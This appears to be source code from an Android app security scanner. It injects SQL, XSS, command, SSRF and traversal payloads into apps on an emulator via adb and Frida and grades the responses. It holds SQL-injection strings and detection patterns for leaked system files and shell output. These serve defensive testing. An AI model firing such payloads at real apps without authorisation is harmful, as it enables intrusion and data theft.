    if (installed.installedByRunner && installed.packageName && payload.keep_installed !== true) {
      await adb(["shell", "am", "force-stop", installed.packageName], { timeoutMs: 20000 }).catch(() => {});
      await adb(["uninstall", installed.packageName], { timeoutMs: 60000 });
    }
    if (toolRoot) fs.rmSync(toolRoot, { recursive: true, force: true });
    if (needsEmulator) endRun();
  }
}

function authorized(req) {
  if (!RUNNER_TOKEN) return false;
  const expected = Buffer.from(`Bearer ${RUNNER_TOKEN}`);
  const actual = Buffer.from(String(req.headers.authorization || ""));
  return actual.length === expected.length && crypto.timingSafeEqual(actual, expected);
}

function sealIfSensitive(value, publicKey) {
  if (!publicKey || typeof value !== "string" || !value || isEnvelopeString(value)) return value;
  try {
    return sealEnvelopeString(publicKey, value);
  } catch {
    return value;
  }
}

function sealObservationSecrets(observation, publicKey) {
  if (!publicKey || !observation || typeof observation !== "object" || typeof observation.value !== "string") return observation;
  const sensitive = observation.sensitive === true
    || observation.credential === true
    || observation.type === "auth.token"
    || /(?:token|secret|password|passwd|pwd|api[_-]?key|session|cookie|auth|credential)/i.test(String(observation.key || observation.name || ""));
  if (!sensitive) return observation;
  return { ...observation, value: sealIfSensitive(observation.value, publicKey) };
}

function sealCommandSecrets(command, publicKey) {
  if (!publicKey || !command || typeof command !== "object") return command;
  const copy = { ...command };
  if (typeof copy.stdout === "string") copy.stdout = sealIfSensitive(copy.stdout, publicKey);
  if (typeof copy.stderr === "string") copy.stderr = sealIfSensitive(copy.stderr, publicKey);
  if (copy.data && typeof copy.data === "object" && Array.isArray(copy.data.rows)) {
    copy.data = {
      ...copy.data,
      rows: copy.data.rows.map((row) => {
        if (!row || typeof row !== "object") return row;
        return Object.fromEntries(Object.entries(row).map(([key, value]) => [
          key,
          typeof value === "string" ? sealIfSensitive(value, publicKey) : value,
        ]));
      }),
    };
  }
  return copy;
}

function sealDeepStrings(value, publicKey) {
  if (typeof value === "string") return sealIfSensitive(value, publicKey);
  if (Array.isArray(value)) return value.map((item) => sealDeepStrings(item, publicKey));
  if (value && typeof value === "object") {
    const out = {};
    for (const [key, item] of Object.entries(value)) out[key] = sealDeepStrings(item, publicKey);
    return out;
  }
  return value;
}

function sealHelperPayload(body, publicKey) {
  if (!publicKey || !body || typeof body !== "object") return body;
  if (Array.isArray(body.commands)) {
    body.commands = body.commands.map((command) => sealCommandSecrets(command, publicKey));
  }
  if (typeof body.logcat_excerpt === "string") {
    body.logcat_excerpt = sealIfSensitive(body.logcat_excerpt, publicKey);
  }
  for (const key of ["probe", "exfil", "effect"]) {
    if (body[key] !== undefined && body[key] !== null) {
      body[key] = sealDeepStrings(body[key], publicKey);
    }
  }
  return body;
}

function sealRunPayload(body, publicKey) {
  if (!publicKey || !body || typeof body !== "object") return body;
  if (Array.isArray(body.commands)) {
    body.commands = body.commands.map((command) => sealCommandSecrets(command, publicKey));
  }
  if (typeof body.logcat_excerpt === "string") {
    body.logcat_excerpt = sealIfSensitive(body.logcat_excerpt, publicKey);
  }
  if (Array.isArray(body.sensitive)) {
    body.sensitive = body.sensitive.map((entry) => (
      entry && typeof entry === "object" && typeof entry.value === "string"
        ? { ...entry, value: sealIfSensitive(entry.value, publicKey) }
        : entry
    ));
  }
  if (Array.isArray(body.logcat_candidates)) {
    body.logcat_candidates = body.logcat_candidates.map((candidate) => {
      if (!candidate || typeof candidate !== "object") return candidate;
      const copy = { ...candidate };
      if (typeof copy.line === "string") copy.line = sealIfSensitive(copy.line, publicKey);
      return copy;
    });
  }
  return body;
}

function sealSuitePayload(body, publicKey) {
  if (!publicKey || !body || typeof body !== "object") return body;
  if (Array.isArray(body.modules)) {
    for (const module of body.modules) {
      if (!module || typeof module !== "object") continue;
      if (Array.isArray(module.observations)) {
        module.observations = module.observations.map((item) => sealObservationSecrets(item, publicKey));
      }
      if (Array.isArray(module.commands)) {
        module.commands = module.commands.map((command) => sealCommandSecrets(command, publicKey));
      }
      if (Array.isArray(module.sensitive)) {
        module.sensitive = module.sensitive.map((entry) => (
          entry && typeof entry === "object" && typeof entry.value === "string"
            ? { ...entry, value: sealIfSensitive(entry.value, publicKey) }
            : entry
        ));
      }
      if (typeof module.logcat_excerpt === "string") {
        module.logcat_excerpt = sealIfSensitive(module.logcat_excerpt, publicKey);
      }
    }
  }
  if (typeof body.logcat_excerpt === "string") {
    body.logcat_excerpt = sealIfSensitive(body.logcat_excerpt, publicKey);
  }
  if (Array.isArray(body.sensitive)) {
    body.sensitive = body.sensitive.map((entry) => (
      entry && typeof entry === "object" && typeof entry.value === "string"
        ? { ...entry, value: sealIfSensitive(entry.value, publicKey) }
        : entry
    ));
  }
  if (Array.isArray(body.logcat_candidates)) {
    body.logcat_candidates = body.logcat_candidates.map((candidate) => {
      if (!candidate || typeof candidate !== "object") return candidate;
      const copy = { ...candidate };
      if (typeof copy.line === "string") copy.line = sealIfSensitive(copy.line, publicKey);
      return copy;
    });
  }
  if (Array.isArray(body.observations)) {
    body.observations = body.observations.map((item) => sealObservationSecrets(item, publicKey));
  }
  return body;
}

function recordSuiteProgress(command) {
  const progress = state.suiteProgress;
  if (!progress || progress.reviewId !== state.suiteReviewId) return;
  if (!Array.isArray(progress.commands)) progress.commands = [];
  const entry = sealCommandSecrets({ ...command }, state.suiteEnvelopeKey);
  const index = entry.id ? progress.commands.findIndex((item) => item.id === entry.id) : -1;
  if (index >= 0) progress.commands[index] = { ...progress.commands[index], ...entry };
  else progress.commands.push(entry);
  progress.executed = progress.commands.length;
  progress.current = {
    id: entry.id || null,
    label: entry.label || entry.id || "probe",
    injection: entry.injection || null,
    argv: Array.isArray(entry.argv) ? entry.argv : null,
    phase: entry.phase || null,
  };
}

function adbCommand(argv) {
  const parts = Array.isArray(argv) ? argv.map((item) => String(item)) : [];
  if (!parts.length) return "";
  if (parts[0] === "frida" || parts[0] === "/opt/venv/bin/frida" || parts[0] === "/opt/venv16/bin/frida") return parts.join(" ");
  if (parts[0] === "shell" && parts.length === 2) return `adb shell ${shellQuote(parts[1])}`;
  return `adb ${parts.join(" ")}`;
}

async function executeSuiteCommand(command) {
  const argv = (Array.isArray(command.argv) ? command.argv : []).map((item) => String(item));
  if (!argv.length) return null;
  // Record the command before it runs so the API/UI can show what is being
  // waited on, even when the first probe takes a long time.
  recordSuiteProgress({
    id: command.id || null,
    label: command.label || null,
    argv,
    phase: command.phase || null,
    probe_id: command.probe_id || null,
    injection: command.injection || null,
    provider_uri: command.provider_uri || null,
    exit_code: null,
    stdout: "",
    stderr: "",
    timed_out: false,
    duration_ms: 0,
    started_at: new Date().toISOString(),
  });
  await waitForInteractiveIdle();
  if (command.tap_action) {
    // A command/extra finding may prefill a field and wait for the user to
    // press an action button. The emulator supplies that finger press.
    const tapped = await tapActionButton();
    const entry = {
      id: command.id || null,
      label: command.label || null,
      permission: command.permission || null,
      argv: tapped ? ["shell", "input", "tap", String(tapped.x), String(tapped.y)] : argv,
      exit_code: tapped ? 0 : 1,
      stdout: tapped
        ? `Tapped ${JSON.stringify(tapped.label)} at ${tapped.x},${tapped.y}\n${tapped.after || ""}`
        : "No actionable button was visible after the payload was delivered.",
      stderr: "",
      timed_out: false,
      duration_ms: tapped?.duration_ms || 0,
      injection: command.injection || null,
      probe_id: command.probe_id || null,
      phase: command.phase || null,
      provider_uri: command.provider_uri || null,
    };
    recordSuiteProgress(entry);
    return entry;
  }
  const maxOutput = Math.min(Math.max(Number(command.max_output) || MAX_OUTPUT, 1000), 250000);
  // `am start` without -W returns after dispatching the intent. Keep a hard
  // bound anyway so a stuck adb connection cannot stall the whole module.
  const isActivityStart = argv[0] === "shell" && /^\s*am\s+start\b/i.test(String(argv[1] || ""));
  const timeoutMs = Math.min(RUN_TIMEOUT_MS, Number(command.timeout_ms) || (isActivityStart ? 30000 : RUN_TIMEOUT_MS));
  let backupFile = null;
  let result;
  if (argv[0] === "backup") {
    try {
      backupFile = backupPath(argv, state.suiteReviewId);
    } catch (error) {
      result = { code: -1, stdout: "", stderr: String(error?.message || error), timed_out: false, duration_ms: 0 };
    }
    if (!result) result = await runAdbBackup(argv, { timeoutMs: Math.max(timeoutMs, 180000) });
  } else {
    result = await adb(argv, { timeoutMs, maxOutput });
  }
  const entry = {
    id: command.id || null,
    label: command.label || null,
    permission: command.permission || null,
    argv,
    exit_code: result.code,
    stdout: truncate(result.stdout, maxOutput),
    stderr: truncate(result.stderr, maxOutput),
    timed_out: result.timedOut,
    duration_ms: result.duration_ms,
    injection: command.injection || null,
    probe_id: command.probe_id || null,
    phase: command.phase || null,
    provider_uri: command.provider_uri || null,
  };
  if (backupFile) {
    if (result.password_required) {
      entry.stderr = truncate([entry.stderr, "The device is asking for a backup password. The runner cannot confirm that prompt."].filter(Boolean).join("\n"));
    }
    attachBackupEvidence(entry, backupFile);
  }
  recordSuiteProgress(entry);
  return entry;
}

function evaluateSuiteCommands(commands, moduleExpect) {
  if (!commands.length) {
    return { status: "skipped", reason: "No matching commands were generated for this module.", commands: [] };
  }
  const results = commands.filter(Boolean).map((command) => {
    const evaluation = evaluate([command], command.expect || moduleExpect || {});
    let status = "inconclusive";
    if (command.timed_out || command.exit_code == null) status = "failed";
    else if (evaluation.matched) status = "confirmed";
    else if (evaluation.denial) status = "not_reproduced";
    else if (command.exit_code !== 0) status = "failed";
    return { ...command, status };
  });
  const confirmed = results.filter((item) => item.status === "confirmed").length;
  const protectedCount = results.filter((item) => item.status === "not_reproduced").length;
  const failed = results.filter((item) => item.status === "failed").length;
  const status = confirmed
    ? "confirmed"
    : protectedCount && !failed
      ? "not_reproduced"
      : failed && !protectedCount
        ? "failed"
        : "inconclusive";
  const parts = [];
  if (confirmed) parts.push(`${confirmed} succeeded`);
  if (protectedCount) parts.push(`${protectedCount} blocked`);
  if (failed) parts.push(`${failed} failed`);
  const reason = parts.length
    ? `${parts.join(", ")} of ${results.length} command${results.length === 1 ? "" : "s"}.`
    : "The commands did not produce a conclusive result.";
  return { status, reason, commands: results };
}

async function runMonkeyModule(module, packageName, moduleLauncher) {
  const events = Math.min(Math.max(100, Number(module.events) || 200), 5000);
  const throttle = Math.min(100, Math.max(10, Number(module.throttle) || 20));
  const argv = ["shell", "monkey", "-p", packageName, "--throttle", String(throttle), "-v", String(events)];
  const timeoutMs = Math.min(420000, Math.max(180000, events * 750 + 30000));
  // Clear logcat first so an earlier crash from another module is not attributed
  // to this run, and restart the app so a previous crash/ANR does not make the
  // monkey abort before it can exercise anything.
  await adb(["logcat", "-c"], { timeoutMs: 15000 }).catch(() => null);
  await adb(["shell", "am", "force-stop", packageName], { timeoutMs: 15000 }).catch(() => null);
  await sleep(700);
  await launchApp(packageName, moduleLauncher).catch(() => null);
  await sleep(3000);
  const result = await adb(argv, { timeoutMs, maxOutput: 30000 });
  const logcat = await adb(["logcat", "-d", "-t", "1500"], { timeoutMs: 30000, maxOutput: 60000 });
  const text = `${result.stdout}\n${result.stderr}\n${logcat.stdout}`;
  const packagePattern = escapeRegExp(packageName);
  const unfocusedWindowAnr = new RegExp(
    `ANR in ${packagePattern}[\\s\\S]{0,600}Application does not have a focused window`,
    "i",
  ).test(text);
  const crash = !unfocusedWindowAnr && new RegExp(
    `FATAL EXCEPTION|ANR in ${packagePattern}|Force finishing.*${packagePattern}|SIGSEGV|tombstone|Process ${packagePattern} .* has died`,
    "i",
  ).test(text);
  const noActivities = /No activities found|aborted due to error|monkey aborted/i.test(text);
  const injectedMatch = result.stdout.match(/Events injected:\s*(\d+)/i);
  const injected = injectedMatch
    ? Number(injectedMatch[1])
    : Math.max(0, ...[...result.stdout.matchAll(/Sending event #(\d+)/g)].map((match) => Number(match[1])));
  const partial = result.timedOut && injected > 0;
  const status = crash ? "confirmed" : noActivities ? "inconclusive" : (result.code === 0 || partial) ? "not_reproduced" : "inconclusive";
  const reason = crash
    ? "A crash or ANR signature was observed during the monkey run."
    : noActivities
      ? "The monkey run could not exercise a launchable activity."
      : result.code === 0
        ? `No crash or ANR signature was observed across ${injected || events} monkey event${(injected || events) === 1 ? "" : "s"}.`
        : partial
          ? `No crash or ANR signature was observed before the monkey time budget; ${injected} of ${events} events were injected.`
          : "The monkey run did not complete cleanly.";
  return {
    id: module.id,
    label: module.label,
    kind: "monkey",
    safety: module.safety,
    status,
    reason,
    events,
    injected_events: injected,
    commands: [{
      id: module.id,
      argv,
      exit_code: result.code,
      stdout: truncate(result.stdout),
      stderr: truncate(result.stderr),
      timed_out: result.timedOut,
      duration_ms: result.duration_ms,
    }],
    logcat_excerpt: truncate(logcat.stdout, 8000),
  };
}

let collaborator = null;
let collaboratorHits = [];

// Keep this in sync with server/src/dynamic/android-suite.js. The lab API
// relay uses 10.0.2.2:8099, so the collaborator must use a different port.
const COLLABORATOR_PORT = Number(process.env.ANDROID_COLLABORATOR_PORT || 8899);

function ensureCollaborator() {
  if (collaborator) return collaborator;
  collaboratorHits = [];
  collaborator = http.createServer((req, res) => {
    collaboratorHits.push({
      method: req.method,
      path: req.url,
      at: Date.now(),
      user_agent: req.headers["user-agent"] || "",
      has_authorization: Boolean(req.headers.authorization),
      has_cookie: Boolean(req.headers.cookie),
    });
    res.statusCode = 200;
    res.setHeader("Content-Type", "text/plain");
    res.end("helioscan-collaborator");
  });
  collaborator.on("error", () => {
    collaborator = null;
  });
  collaborator.listen(COLLABORATOR_PORT, "0.0.0.0");
  return collaborator;
}

function resetCollaboratorHits() {
  collaboratorHits = [];
}

function stripInjectionPayload(text, payload) {
  const value = String(payload || "");
  if (!value) return String(text || "");
  const escaped = [...value].map((char) => char.replace(/[.*+?^${}()|[\]\\]/g, "\\$&"));
  // `adb shell input text` may leave backslashes before special characters.
  const pattern = new RegExp(escaped.map((char) => `\\\\*${char}`).join(""), "g");
  return String(text || "").replace(pattern, "");
}

function decodeXmlText(value) {
  return String(value ?? "")
    .replace(/&#(x[0-9a-f]+|\d+);/gi, (match, code) => {
      const number = code[0].toLowerCase() === "x" ? parseInt(code.slice(1), 16) : parseInt(code, 10);
      return Number.isFinite(number) ? String.fromCodePoint(number) : match;
    })
    .replace(/&quot;/g, '"')
    .replace(/&apos;/g, "'")
    .replace(/&lt;/g, "<")
    .replace(/&gt;/g, ">")
    .replace(/&amp;/g, "&");
}

function uiTextFromXml(xml) {
  return uiNodes(xml || "")
    .map((node) => [node.text, node.contentDesc].filter(Boolean).join(" ").trim())
    .filter(Boolean)
    .join("\n");
}

function injectionObservation(payload, output) {
  const payloadId = payload?.id || "injection";
  const payloadValue = String(payload?.value || "");
  const rawText = String(output || "");
  const uiXml = (rawText.match(/<hierarchy[\s\S]*?<\/hierarchy>/i) || [""])[0];
  const parsedUiText = uiTextFromXml(uiXml);
  const readable = parsedUiText || rawText.replace(/<[^>]+>/g, " ");
  const text = stripInjectionPayload(readable.replace(/%s/g, " "), payloadValue);
  const evidenceText = stripInjectionPayload(readable, payloadValue).replace(/\n{3,}/g, "\n\n").trim().slice(0, 4000);
  const signal = (status, reason, kind = payloadId) => ({
    signal: true,
    status,
    reason,
    kind,
    payload: payloadValue,
    evidence: evidenceText,
  });
  const cls = String(payloadId).toLowerCase();
  const is = (...names) => names.some((name) => cls === name || cls.startsWith(`${name}-`));
  // A system ANR dialog or a WebView navigation rejection is not proof that
  // the app executed the payload. These are common on slow emulators and were
  // previously misread as a confirmed XSS because the marker appeared in logs.
  if (/isn't responding|is not responding|Application Not Responding/i.test(uiXml)
    || /Refusing to load for invalid virtual URL/i.test(rawText)) {
    return {
      signal: false,
      status: "inconclusive",
      reason: "The probe captured a system ANR dialog or a rejected WebView navigation; the marker was not rendered by the app.",
      kind: payloadId,
      payload: payloadValue,
      evidence: evidenceText,
    };
  }
  if (is("lfi", "traversal", "xxe") && /root:x:0:0|bin:x:0:0|127\.0\.0\.1\s+localhost|HELIOSCAN_LFI/i.test(text)) {
    return signal("confirmed", "The input returned local file content.", cls === "xxe" ? "xxe" : (cls === "traversal" ? "traversal" : "lfi"));
  }
  if (is("sqli") && /SQLiteException|no such column|no such table|sqlite_master|sqlite_version|unrecognized token/i.test(text)) {
    return signal("confirmed", "The input produced a database error or schema leak.", "sqli");
  }
  if (is("ssrf") && /upstream status:\s*[23]\d\d/i.test(text) && !/preview failed|unexpected end of stream|failed to connect/i.test(text)) {
    return signal("confirmed", "The app displayed an upstream response for a URL typed into the form, indicating the server fetched that URL.", "ssrf");
  }
  if (is("command") && /uid=\d+\([^)]*\)\s+gid=/i.test(text)) {
    return signal("confirmed", "The input produced shell command output.", "command");
  }
  if (/FATAL EXCEPTION|has died|ANR in /i.test(text)) {
    return signal("needs_validation", "The input produced a crash or ANR signature.");
  }
  if (is("redirect") && /Location:\s*https:\/\/example\.invalid|example\.invalid\/redirect/i.test(text)) {
    return signal("needs_validation", "The input reached a redirect sink.", "redirect");
  }
  if (is("crlf") && /Set-Cookie:\s*scan=1|%0d%0a/i.test(text)) {
    return signal("needs_validation", "The input reached a response or log sink with CRLF markers.", "crlf");
  }
  const strippedUi = stripInjectionPayload(parsedUiText || uiXml, payloadValue);
  if (is("xss") && /HELIOSCAN_XSS/i.test(strippedUi)) {
    return signal("confirmed", "The submitted payload rendered the DOM marker in the app UI.", "xss");
  }
  if (is("xss") && /HELIOSCAN_XSS/i.test(text)) {
    return signal("needs_validation", "The marker appeared in logs but was not rendered in the app UI.", "xss");
  }
  if (is("xss") && /WebView.*(javascript:|data:text\/html)|javascript:alert/i.test(text)) {
    return signal("needs_validation", "The input reached a WebView JavaScript sink, but the DOM marker was not visible in the app UI.", "xss");
  }
  if (is("ssti") && /21993|TemplateException|freemarker|velocity|handlebars|jinja/i.test(text)) {
    return signal("confirmed", "A template expression was evaluated.", "ssti");
  }
  if (is("nosql") && (/MongoError|MongoServerError|NoSQL/i.test(text) || /\$where\b|\$ne\b/.test(text))) {
    return signal("needs_validation", "A NoSQL operator or database error was observed.", "nosql");
  }
  if (is("ldap") && /LDAPException|Invalid DN|javax\.naming|ldap:\/\//i.test(text)) {
    return signal("needs_validation", "An LDAP error or reference was observed.", "ldap");
  }
  if (is("xpath") && /XPathException|Invalid XPath|nodeset|XPath syntax/i.test(text)) {
    return signal("needs_validation", "An XPath error was observed.", "xpath");
  }
  if (is("xslt") && /XSLT|TransformerException|xsl:version/i.test(text)) {
    return signal("needs_validation", "An XSLT transformer or error was observed.", "xslt");
  }
  if (is("deserialization") && /ClassNotFoundException|InvalidClassException|SerializationException|ObjectInputStream|UnpicklingError/i.test(text)) {
    return signal("needs_validation", "A deserialization error or class-loading reference was observed.", "deserialization");
  }
  if (is("graphql") && /__schema|GraphQL|introspection/i.test(text)) {
    return signal("needs_validation", "GraphQL schema or parser output was observed.", "graphql");
  }
  if (is("prompt") && /HELIOSCAN_PROMPT/i.test(text)) {
    return signal("confirmed", "A prompt-injection marker was returned.", "prompt");
  }
  if (is("log") && /HELIOSCAN_LOG/i.test(text)) {
    return signal("needs_validation", "A log-injection marker was observed.", "log");
  }
  return null;
}

function uiPayloadsForField(field, payloads) {
  const label = `${field?.label || ""} ${field?.text || ""} ${field?.resourceId || ""} ${field?.contentDesc || ""}`.toLowerCase();
  const preferred = /cmd|command|exec|shell/.test(label)
    ? ["command", "command-pipe", "command-subshell", "command-backtick", "sqli", "xss"]
    : /url|uri|link|redirect|web|http/.test(label)
      ? ["ssrf-loopback", "ssrf", "ssrf-redirect", "redirect", "redirect-bypass", "xss", "xss-data", "traversal"]
      : ["sqli", "sqli-or", "sqli-union", "sqli-version", "sqli-comment", "sqli-blind-true", "sqli-blind-false", "sqli-blind-hard-true", "sqli-blind-hard-false", "xss-script"];
  const byId = new Map(payloads.map((payload) => [payload.id, payload]));
  const selected = preferred.map((id) => byId.get(id)).filter(Boolean);
  if (selected.length) return selected.slice(0, 10);
  return payloads.slice(0, 6);
}

const SUBMIT_LABEL = /^(search|find|go|fetch|preview|load|submit|send|open|login|sign.?in|scan|continue|next|ok|export)$/i;

// A screen can have several inputs. Pick the clickable action on the same row
// or just below that field. A button that only matches by label, such as the
// first Search on the page, is not a submit for every other field.
function submitNodeForField(field, nodes) {
  const candidates = (nodes || []).filter((node) => (
    node.clickable
    && !/EditText/i.test(String(node.className || ""))
    && (!field?.package || !node.package || node.package === field.package)
    && SUBMIT_LABEL.test(String(node.text || node.contentDesc || "").trim())
  ));
  if (!candidates.length) return null;
  const bounds = field?.bounds;
  if (!bounds) return candidates[0];
  const fy = (bounds.y1 + bounds.y2) / 2;
  const fh = Math.max(1, bounds.y2 - bounds.y1);
  let best = null;
  let bestScore = Infinity;
  for (const candidate of candidates) {
    const box = candidate.bounds;
    if (!box) continue;
    const cy = (box.y1 + box.y2) / 2;
    const sameRow = Math.abs(cy - fy) <= Math.max(fh, 120);
    const below = cy > bounds.y2 && cy - bounds.y2 <= 260;
    if (!sameRow && !below) continue;
    const side = sameRow && (box.x1 >= bounds.x2 - 20 || box.x2 <= bounds.x1 + 20)
      ? Math.min(Math.abs(box.x1 - bounds.x2), Math.abs(bounds.x1 - box.x2))
      : Math.abs((box.x1 + box.x2) / 2 - (bounds.x1 + bounds.x2) / 2);
    const score = (sameRow ? 0 : 300) + Math.abs(cy - fy) * 2 + side;
    if (score < bestScore) {
      bestScore = score;
      best = candidate;
    }
  }
  return best;
}

function detectBooleanUiOracle(commands) {
  const pairs = [
    { trueId: "sqli-blind-true", falseId: "sqli-blind-false", truePayload: "zz' OR 1=1--", falsePayload: "zz' AND 1=2--" },
    { trueId: "sqli-blind-hard-true", falseId: "sqli-blind-hard-false", truePayload: "zz'OR(1=1)OR'x'='x", falsePayload: "zz'AND(1=2)AND'x'='x" },
  ];
  const stripPayload = (text, payload) => {
    const escaped = [...payload].map((char) => char.replace(/[.*+?^${}()|[\]\\]/g, "\\$&")).join("");
    return text.replace(new RegExp(escaped, "gi"), " ");
  };
  for (const pair of pairs) {
    const targets = [];
    for (const command of commands) {
      const match = String(command.id || "").match(new RegExp(`^(injection:(?:ui|webview)):(\\d+):(?:${pair.trueId}|${pair.falseId}):observe$`));
      if (match) targets.push({ prefix: match[1], index: match[2] });
    }
    const seenTargets = new Set();
    const uniqueTargets = targets.filter((target) => {
      const key = `${target.prefix}:${target.index}`;
      if (seenTargets.has(key)) return false;
      seenTargets.add(key);
      return true;
    });
    const readable = (text) => {
      let value = String(text || "");
      value = stripPayload(value, pair.truePayload);
      value = stripPayload(value, pair.falsePayload);
      return value.replace(/\s+/g, " ").trim();
    };
    const displayText = (text) => {
      let value = String(text || "");
      value = stripPayload(value, pair.truePayload);
      value = stripPayload(value, pair.falsePayload);
      return value.replace(/[ \t]+/g, " ").replace(/\n{3,}/g, "\n\n").trim();
    };
    for (const { prefix, index } of uniqueTargets) {
      const trueCommand = commands.find((command) => command.id === `${prefix}:${index}:${pair.trueId}:observe`);
      const falseCommand = commands.find((command) => command.id === `${prefix}:${index}:${pair.falseId}:observe`);
      if (!trueCommand || !falseCommand) continue;
      const trueText = readable(trueCommand.stdout);
      const falseText = readable(falseCommand.stdout);
      if (!trueText || !falseText || trueText === falseText) continue;
      const trueDisplay = displayText(trueCommand.stdout);
      const falseDisplay = displayText(falseCommand.stdout);
      const normalize = (text) => text.replace(/\b(?:true|false|yes|no)\b/gi, "<bool>");
      if (normalize(trueText) !== normalize(falseText)) continue;
      const trueHit = /\b(?:true|yes)\b/i.test(trueText) && !/\b(?:false|no)\b/i.test(trueText);
      const falseHit = /\b(?:false|no)\b/i.test(falseText) && !/\b(?:true|yes)\b/i.test(falseText);
      if (!trueHit || !falseHit) continue;
      const field = trueCommand.ui_field || `field ${Number(index) + 1}`;
      const typeCommand = (id) => commands.find((command) => command.id === `${prefix}:${index}:${id}:type`);
      const submitCommand = (id) => commands.find((command) => command.id === `${prefix}:${index}:${id}:submit`);
      const flowEntry = (label, command) => command ? {
        id: command.id || null,
        label,
        command: adbCommand(command.argv),
        stdout: truncate(String(command.stdout || "")),
        stderr: truncate(String(command.stderr || "")),
        exit_code: command.exit_code ?? null,
      } : null;
      const flow = [
        flowEntry("Type true payload", typeCommand(pair.trueId)),
        flowEntry("Submit true payload", submitCommand(pair.trueId)),
        flowEntry("Observe true response", trueCommand),
        flowEntry("Type false payload", typeCommand(pair.falseId)),
        flowEntry("Submit false payload", submitCommand(pair.falseId)),
        flowEntry("Observe false response", falseCommand),
      ].filter(Boolean);
      return {
        type: "injection.sqli",
        kind: "sqli",
        status: "confirmed",
        signal: true,
        reason: "The app returned true for a SQL true-condition payload and false for the matching false-condition payload, indicating a boolean-based blind SQL injection oracle.",
        title: "SQL injection through app input",
        field,
        payload: pair.truePayload,
        false_payload: pair.falsePayload,
        command: flow[0]?.command || "",
        commands: flow,
        evidence: `True payload: ${pair.truePayload}\n${trueDisplay}\n\nFalse payload: ${pair.falsePayload}\n${falseDisplay}`.slice(0, 4000),
        reproduction: {
          field,
          payload: pair.truePayload,
          false_payload: pair.falsePayload,
          steps: [
            `Open the app and enter the true-condition payload in ${field}.`,
            "Submit it and record the true response.",
            "Repeat with the matching false-condition payload and compare the responses.",
          ],
          expected: "The true and false conditions produce different boolean results.",
        },
      };
    }
  }
  return null;
}


function parseFridaObservations(text) {
  const observations = [];
  for (const line of String(text || "").split(/\r?\n/)) {
    const parsed = parseFridaLine(line);
    if (!parsed) continue;
    if (parsed.type === "send" && parsed.payload?.type) observations.push(normalizeObservation(parsed.payload));
    else if (parsed.type) observations.push(parsed);
  }
  return observations;
}

function compactDomCatalog(catalog) {
  return {
    type: "webview.dom.catalog",
    url: catalog.url || null,
    route: catalog.route || null,
    title: catalog.title || null,
    headings: Array.isArray(catalog.headings) ? catalog.headings.slice(0, 10) : [],
    fields: (Array.isArray(catalog.fields) ? catalog.fields : []).slice(0, 40).map((field) => ({
      kind: field.kind || null,
      tag: field.tag || null,
      type: field.type || null,
      name: field.name || null,
      id: field.id || null,
      placeholder: field.placeholder || null,
      label: field.label || null,
      disabled: Boolean(field.disabled),
      readonly: Boolean(field.readonly),
      in_form: Boolean(field.in_form),
    })),
    buttons: (Array.isArray(catalog.buttons) ? catalog.buttons : []).slice(0, 40).map((item) => ({
      text: item.text || item.aria_label || null,
      type: item.type || null,
      disabled: Boolean(item.disabled),
      in_form: Boolean(item.in_form),
    })),
    links: (Array.isArray(catalog.links) ? catalog.links : []).slice(0, 50).map((item) => ({
      text: item.text || item.aria_label || null,
      path: item.href_path || null,
      external: Boolean(item.external),
    })),
    forms: (Array.isArray(catalog.forms) ? catalog.forms : []).slice(0, 20),
  };
}

async function collectWebViewDomCatalog(packageName, { timeoutSeconds = 5 } = {}) {
  const pid = await currentPackagePid(packageName).catch(() => "");
  if (!pid) return { catalogs: [], observations: [], error: "The app process is not running." };
  const ready = await ensureFrida().catch(() => false);
  if (!ready) return { catalogs: [], observations: [], error: state.fridaReason || "Frida server is unavailable." };
  const script = path.join(FRIDA_DIR, "ui_catalog.js");
  if (!fs.existsSync(script)) return { catalogs: [], observations: [], error: "ui_catalog.js is not installed in the runner image." };
  const argv = ["frida", "-U", "-p", pid, "-l", script, "-q", "-t", String(timeoutSeconds)];
  const result = await run(argv, { timeoutMs: (timeoutSeconds + 6) * 1000, maxOutput: 60000 }).catch(() => null);
  const output = `${result?.stdout || ""}\n${result?.stderr || ""}`;
  const observations = parseFridaObservations(output);
  const catalogs = observations.filter((item) => item.type === "webview.dom.catalog" && item.ok !== false);
  const errors = observations.filter((item) => /^webview\.dom\.error$/.test(String(item.type || "")));
  return {
    catalogs,
    observations,
    error: catalogs.length ? null : (errors[0]?.message || (result?.timedOut ? "WebView DOM catalog probe timed out." : "No live WebView DOM was reachable.")),
  };
}

async function runWebViewDomProbe(packageName, job, { timeoutSeconds = 5 } = {}) {
  const pid = await currentPackagePid(packageName).catch(() => "");
  if (!pid) return { ok: false, error: "The app process is not running.", observations: [] };
  const ready = await ensureFrida().catch(() => false);
  if (!ready) return { ok: false, error: state.fridaReason || "Frida server is unavailable.", observations: [] };
  const template = path.join(FRIDA_DIR, "ui_probe.js");
  if (!fs.existsSync(template)) return { ok: false, error: "ui_probe.js is not installed in the runner image.", observations: [] };
  const source = fs.readFileSync(template, "utf8");
  const safeJob = JSON.parse(JSON.stringify(job));
  const jobLiteral = JSON.stringify(safeJob).replace(/</g, "\\u003c").replace(/\u2028/g, "\\u2028").replace(/\u2029/g, "\\u2029");
  const generated = path.join(os.tmpdir(), `frida-ui-probe-${crypto.randomBytes(4).toString("hex")}.js`);
  try {
    fs.writeFileSync(generated, source.replace("__HELIOSCAN_UI_JOB__", jobLiteral), "utf8");
    const argv = ["frida", "-U", "-p", pid, "-l", generated, "-q", "-t", String(timeoutSeconds)];
    const result = await run(argv, { timeoutMs: (timeoutSeconds + 5) * 1000, maxOutput: 60000 }).catch(() => null);
    const output = `${result?.stdout || ""}\n${result?.stderr || ""}`;
    const observations = parseFridaObservations(output);
    const jobId = safeJob.id || null;
    const matchesJob = (item) => !jobId || item.job_id === jobId;
    const probe = observations.find((item) => item.type === "webview.ui.probe" && matchesJob(item));
    const after = observations.find((item) => item.type === "webview.ui.probe.after" && matchesJob(item));
    const probeError = observations.find((item) => /^webview\.ui\.probe\.(?:error|none)$/.test(String(item.type || "")) && matchesJob(item));
    return {
      ok: Boolean(probe?.ok),
      reason: probe?.reason || probeError?.message || null,
      probe: probe || null,
      after: after || null,
      observations,
      argv,
      output,
      timed_out: Boolean(result?.timedOut),
    };
  } finally {
    fs.rmSync(generated, { force: true });
  }
}

const UI_NAV_DESTRUCTIVE = /delete|remove|reset|logout|log out|sign out|uninstall|clear|wipe|erase|pay|purchase|buy|subscribe|donate|checkout|order|call|dial|sms|share|upload|install|update|uninstall|cancel|disable|deactivate|revoke|allow|deny|grant|submit|send|save|apply|confirm|verify|resend|close account|forgot|register|sign ?up/i;
